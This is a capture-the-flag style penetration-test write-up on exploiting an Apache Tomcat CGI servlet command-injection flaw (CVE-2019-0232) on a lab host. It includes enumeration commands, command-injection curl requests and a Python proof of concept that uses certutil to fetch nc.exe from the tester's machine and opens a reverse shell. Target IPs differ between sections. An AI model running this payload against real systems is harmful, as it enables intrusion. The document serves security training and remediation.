# Inlanefreight – Tomcat CGI RCE Skills Assessment

**HTB ID:** XXXXX
**Severity:** Critical
**Target:** `10.129.2.122`
**Vulnerability:** CVE-2019-0232 — Apache Tomcat CGI Servlet Remote Code Execution

---

## 1. Introduction

This write-up documents an internal penetration test performed against the `THINC.local` domain as part of an HTB skills assessment. The objective was to identify and exploit vulnerabilities on in-scope hosts and demonstrate end-to-end compromise, from enumeration through to remote code execution.


---

## 2. High-Level Summary

During this assessment, several alarming vulnerabilities were identified on the target network. Testing resulted in administrative-level access to multiple systems, primarily due to outdated software versions and poor security configurations — most notably an unpatched Apache Tomcat instance vulnerable to CGI Servlet RCE.

### Recommendations
- Patch all identified vulnerabilities to prevent exploitation.
- Place affected systems on a regular patch management cycle, since new vulnerabilities continue to be discovered over time.
- Disable the Tomcat CGI servlet where it is not explicitly required, and set `enableCmdLineArguments` to `false`.

---

## 3. Methodology

A standard penetration testing methodology was followed throughout the assessment:

1. **Information Gathering** — identifying scope and in-scope IP ranges.
2. **Service Enumeration** — port scanning and service/version identification on each host.
3. **Penetration** — exploiting identified vulnerabilities to gain access (10 of 50 systems compromised in the full exam environment).
4. **Maintaining Access** — administrative accounts and a Meterpreter service were added to compromised hosts to preserve access.
5. **House Cleaning** — all added accounts, passwords, and Meterpreter services were removed from systems at the end of testing.

---

## 4. Apache Tomcat Servlet CGI Remote Code Execution

### 4.1 Service Enumeration

**Port scan results — `10.129.2.122`**

| Port | Service | Notes |
|------|---------|-------|
| 21/tcp | FTP | Microsoft ftpd, anonymous login allowed, read-only access to `website_backup/` (web root mirror) |
| 80/tcp | HTTP | Microsoft IIS 10.0, static "Freight Logistics, Inc" site, internal domain disclosed: `inlanefreight.local` |
| 135/139/445/tcp | RPC/NetBIOS/SMB | Signing enabled but not required |
| 3389/tcp | RDP | Confirms hostname `APPS-SKILLS1`, Windows Server 2019 (build 10.0.17763) |
| 5985/tcp | WinRM | Microsoft HTTPAPI |
| 8000/tcp | Jetty 9.4.42 | `robots.txt` disallows all |
| 8009/tcp | AJP | Apache JServ Protocol, tied to the Tomcat instance |
| 8080/tcp | Apache Tomcat/Coyote 1.1 | Version 9.0.0.M1, confirmed via `/docs/` page title — vulnerable to **CVE-2019-0232** |

```bash
nmap -Pn -n 10.129.2.122 | grep open | cut -d/ -f1 | sed 'N;s/\n/, /g'
```

![Port scan results](images/scan.png)

### 4.2 Initial Access

**Vulnerability explanation:**
Apache Tomcat 9.0.0.M1 is vulnerable to CVE-2019-0232, caused by improper parsing of Windows command-line arguments, which allows an attacker to inject OS commands. Affected versions: Tomcat 9.0.0.M1–9.0.17, 8.5.0–8.5.39, and 7.0.0–7.0.93. Exploitation requires the CGI servlet to be enabled.

**Fix:** Set `enableCmdLineArguments` to `false` and disable the CGI servlet.

**Steps to reproduce:**

**1. Confirm the Tomcat version**
```bash
curl -s http://10.129.1.254:8080/docs/ | grep Tomcat
```

**2. Discover the CGI endpoint**
```bash
ffuf -w /usr/share/wordlists/dirb/common.txt:FUZZ -u http://10.129.1.254:8080/cgi/FUZZ.bat -mc 200
```

![ffuf discovery of the CGI endpoint](images/ffuf.png)

**3. Confirm command execution and locate the flag**
```bash
curl "http://10.129.1.254:8080/cgi/cmd.bat?&dir"
curl "http://10.129.1.254:8080/cgi/cmd.bat?&dir+C:\Users\Administrator\Desktop"
```

![Confirmed RCE via cmd.bat](images/curl.png)

**Proof of Concept:**
```python
#!/usr/bin/env python3
"""
CVE-2019-0232 - Apache Tomcat CGI Servlet RCE
Target: Apache Tomcat 9.0.0.M1 with enableCmdLineArguments on Windows
"""
import time
import requests

host = '10.129.2.122'        # target IP
port = '8080'                # Tomcat port
server_ip = '10.10.14.199'   # your tun0 IP (hosting nc.exe)
server_port = '8888'         # port your HTTP server is running on
nc_port = '1234'             # port your nc listener is on

# Stage 1: download nc.exe onto the target via certutil
url1 = (
    f"{host}:{port}/cgi/cmd.bat?"
    "&&C%3a%5cWindows%5cSystem32%5ccertutil"
    "+-urlcache+-split+-f+http%3A%2F%2F"
    f"{server_ip}%3A{server_port}%2Fnc%2Eexe+nc.exe"
)

# Stage 2: execute nc.exe to call back to our listener
url2 = (
    f"{host}:{port}/cgi/cmd.bat?&nc.exe+{server_ip}+{nc_port}+-e+cmd.exe"
)

try:
    print(f"[*] Stage 1: downloading nc.exe to target")
    print(f"    {url1}")
    requests.get("http://" + url1, timeout=10)
    time.sleep(2)

    print(f"[*] Stage 2: executing reverse shell")
    print(f"    {url2}")
    requests.get("http://" + url2, timeout=10)
    print("[+] Payload sent. Check your nc listener.")
except Exception as e:
    print(f"[-] Error: {e}")
```

---

## 5. Takeaways

- Legacy milestone/pre-release software (Tomcat `9.0.0.M1`) was exposed and left unpatched, enabling a known, public CVE to be exploited directly.
- Anonymous FTP access unnecessarily exposed a copy of the web root.
- Defense-in-depth failures (e.g. CGI servlet enabled by default) turned a single misconfiguration into full remote code execution.

---

*Write-up based on a completed HTB skills assessment. Lab/target details are illustrative of the exercise environment.*
